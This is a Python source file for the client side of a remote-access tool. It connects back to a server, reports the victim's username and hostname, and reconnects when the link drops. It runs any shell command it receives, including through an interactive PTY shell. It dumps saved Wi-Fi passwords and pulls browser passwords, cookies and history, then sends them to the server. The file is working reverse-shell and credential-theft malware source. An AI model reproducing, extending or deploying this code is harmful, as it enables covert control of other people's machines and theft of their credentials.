import json
import os
import platform
import socket
import subprocess
import sys
import time
from typing import Literal, Tuple

from ..config.settings import settings
from ..payloads import BrowserPasswordExtractor
from ..utils import APP_COMMANDS, CLIENT_COMMANDS, SERVER_COMMANDS, UNIVERSAL_COMMANDS
from ..utils.browser_args import parse_browser_command
from ..utils.commands import CommandID
from .logger import log
from .pty_bridge import PtyBridge
from .tcp_base import TCPBase

__all__ = ["Client"]


class Client(TCPBase):
    def __init__(
        self,
        ip: str,
        port: int | str,
        no_stdout: bool = False,
        verbose: bool = False,
    ) -> None:
        self.no_stdout: bool = no_stdout
        self.verbose: bool = verbose
        self._pty: PtyBridge = PtyBridge()
        super().__init__(ip, port)

    def _log(
        self,
        message: str,
        severity: Literal["info", "success", "error", "warning", "debug"] = "info",
        heading: str = "",
    ) -> None:
        """Only log when --verbose is set and no_stdout is off."""
        if not self.no_stdout and self.verbose:
            log(message, severity=severity, heading=heading)

    def listen(self) -> None:
        while True:
            try:
                # Recreate socket per connection attempt
                self.socket = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                self.socket.connect((self.ip, self.port))

                payload = {
                    "type": "handshake",
                    "pwd": os.getcwd(),
                    "username": os.getlogin(),
                    "hostname": socket.gethostname(),
                }
                self.send_json(self.socket, payload)

                if not self.no_stdout:
                    log(
                        f"tcp://{self.ip}:{self.port}",
                        severity="info",
                        heading="Connected Successfully",
                    )

                status = self._handle_command()
                if status == "close":
                    break

            except (
                ConnectionRefusedError,
                ConnectionAbortedError,
                ConnectionResetError,
                ConnectionError,
                OSError,
            ) as e:
                if not self.no_stdout:
                    log(f"Connection error: {e}. Retrying in 5s...", severity="warning")
            except Exception as e:
                if not self.no_stdout:
                    log(f"Unexpected error: {e}. Retrying in 5s...", severity="error")

            try:
                self.socket.close()
            except OSError:
                pass

            time.sleep(settings.reconnect_interval)

        if not self.no_stdout:
            log("Client terminated.", severity="info")

    # PTY callbacks
    def _on_pty_output(self, data: bytes) -> None:
        """Callback from PtyBridge: forward raw bytes to server."""
        self.send_json(self.socket, {"type": "pty_output", "data": data.hex()})

    def _on_pty_exit(self) -> None:
        """Callback from PtyBridge: notify server that shell process died."""
        self.send_json(self.socket, {"type": "pty_end", "reason": "Shell exited"})

    # Command dispatch
    def _handle_command(self) -> Literal["dropped", "close"]:
        while True:
            try:
                request = self.read_json(self.socket)
            except OSError:
                return "dropped"

            if not request:
                return "dropped"

            pkt_type = str(request.get("type", ""))

            if pkt_type == "command" and request.get("content") == "close_signal":
                if not self.no_stdout:
                    log("Server requested complete termination.", severity="info")
                return "close"

            if pkt_type == "pty_cmd":
                if not self._pty.is_running():
                    self._pty.start(
                        output_callback=self._on_pty_output,
                        exit_callback=self._on_pty_exit,
                    )
                raw = str(request.get("content", ""))
                self._pty.write(raw.encode("utf-8", errors="replace"))
                continue

            if pkt_type == "pty_input":
                raw_hex = str(request.get("data", ""))
                try:
                    self._pty.write(bytes.fromhex(raw_hex))
                except ValueError:
                    pass
                continue

            if pkt_type == "pty_resize":
                rows = int(request.get("rows", 24))
                cols = int(request.get("cols", 80))
                self._pty.resize(rows, cols)
                continue

            if pkt_type == "pty_end":
                # Echo pty_end back to server to unblock its selective-read loop.
                self.send_json(self.socket, {"type": "pty_end", "reason": "Ack"})
                continue

            command = ""
            if pkt_type == "command":
                command = str(request.get("content", "")).strip()
            if not command:
                continue

            self._log(command, severity="info", heading="Command Received ->")

            if command.startswith("!"):
                command = command.lstrip().removeprefix("!").lstrip()

            cmd_base = command.split(" ")[0]

            server_names = {c.name for c in SERVER_COMMANDS}
            client_names = {c.name for c in CLIENT_COMMANDS}
            app_names = {c.name for c in APP_COMMANDS}
            universal_names = {c.name for c in UNIVERSAL_COMMANDS}

            if command in server_names or cmd_base in server_names:
                self._handle_server_only_commands(command)
            elif command in client_names or cmd_base in client_names:
                self._handle_client_specific_commands(command)
            elif command in app_names or cmd_base in app_names:
                self._handle_app_specific_commands(command)
            elif command in universal_names:
                self._handle_universal_commands(command)
            else:
                log("Running shell command...", severity="warning")
                self.execute_shell(command, send=True)

    def _handle_server_only_commands(self, command: str) -> None:
        lc = command.lower()
        if lc == CommandID.CLEAN:
            self.terminal_wipe("clean")
            self.send()
        else:
            self.execute_shell(command, send=True)

    def _handle_client_specific_commands(self, command: str) -> None:
        lc = command.lower()
        if lc == CommandID.PWD:
            self.send(os.getcwd())
        elif lc.startswith(CommandID.CD + " "):
            path = command[len(CommandID.CD) + 1 :].strip()
            try:
                os.chdir(os.path.realpath(os.path.expanduser(path)))
                self.send(os.getcwd())
            except Exception as e:
                self.send(f"{e}", status="error")

    def _handle_app_specific_commands(self, command: str) -> None:
        command = command.strip()
        is_windows = platform.system() == "Windows"

        if command == CommandID.LIST_WIFI:
            shell_cmd = (
                "netsh wlan show profile" if is_windows else "nmcli connection show"
            )
            self.execute_shell(shell_cmd, send=True)

        elif command.startswith(CommandID.GET_WIFI):
            ssid = command[len(CommandID.GET_WIFI) :].strip()
            shell_cmd = (
                f"netsh wlan show profile {ssid} key=clear"
                if is_windows
                else f"nmcli --show-secrets connection show {ssid} | grep 802-11-wireless-security.psk:"
            )
            self.execute_shell(shell_cmd, send=True)

        elif command.split(" ", 1)[0] in (
            CommandID.GET_PASSWORDS,
            CommandID.GET_HISTORY,
            CommandID.GET_COOKIES,
            CommandID.GET_BROWSER_ALL,
        ):
            try:
                options = parse_browser_command(command)
            except ValueError as e:
                self.send(f"Invalid command flags: {e}", status="error")
                return

            extractor = BrowserPasswordExtractor()
            browsers = options.browsers or None
            additional_paths = options.additional_paths or None

            if options.base_command == CommandID.GET_PASSWORDS:
                output = extractor.extract_passwords(
                    browsers=browsers, additional_paths=additional_paths
                )
                self._log("Extracted password entries", severity="info")
                self.send(json.dumps(output))
            elif options.base_command == CommandID.GET_HISTORY:
                output = extractor.extract_history(
                    browsers=browsers, additional_paths=additional_paths
                )
                self.send(json.dumps(output))
            elif options.base_command == CommandID.GET_COOKIES:
                output = extractor.extract_cookies(
                    browsers=browsers, additional_paths=additional_paths
                )
                self.send(json.dumps(output))
            elif options.base_command == CommandID.GET_BROWSER_ALL:
                all_output = extractor.extract_all(
                    browsers=browsers, additional_paths=additional_paths
                )
                self.send(json.dumps(all_output))

    def _handle_universal_commands(self, command: str) -> None:
        if command.lower() == CommandID.EXIT:
            try:
                self._pty.stop()
                self.send("exited", status="success")
            except Exception:
                pass
            finally:
                self.close(self.socket)

    def execute_shell(self, command: str, send: bool = False) -> Tuple[bytes, bytes]:
        """Execute shell commands using subprocess module."""
        process = subprocess.Popen(
            command,
            shell=True,
            stdin=subprocess.PIPE,
            stdout=subprocess.PIPE,
            stderr=subprocess.PIPE,
        )
        output, error = process.communicate()
        if process.stdin:
            process.stdin.close()
        if process.stdout:
            process.stdout.close()
        if process.stderr:
            process.stderr.close()

        if send:
            if output:
                self.send(output.decode("utf-8", errors="replace"), status="success")
            elif error:
                self.send(error.decode("utf-8", errors="replace"), status="error")
            else:
                self.send()
        return output, error

    def send(
        self,
        message: str = "",
        status: Literal["success", "error", "info"] = "success",
        print_on_success: bool = False,
    ) -> bool:
        """Sends a structured JSON response."""
        payload = {"type": "response", "status": status, "content": message}
        response = self.send_json(self.socket, payload, print_on_success)

        if self.no_stdout:
            return response

        if response:
            self._log(f"Response sent ({len(message)} bytes)", severity="info")
            return True

        self._log(
            "Failed to send response.", severity="error", heading="Response Failed"
        )
        return False

    def close(self, client: socket.socket) -> None:
        try:
            self.socket.close()
        except OSError:
            pass

    def _log_error_and_exit(self, message: str, heading: str = "") -> None:
        if not self.no_stdout:
            log(message, severity="error", heading=heading)
        try:
            self.socket.close()
        except OSError:
            pass
        sys.exit(1)
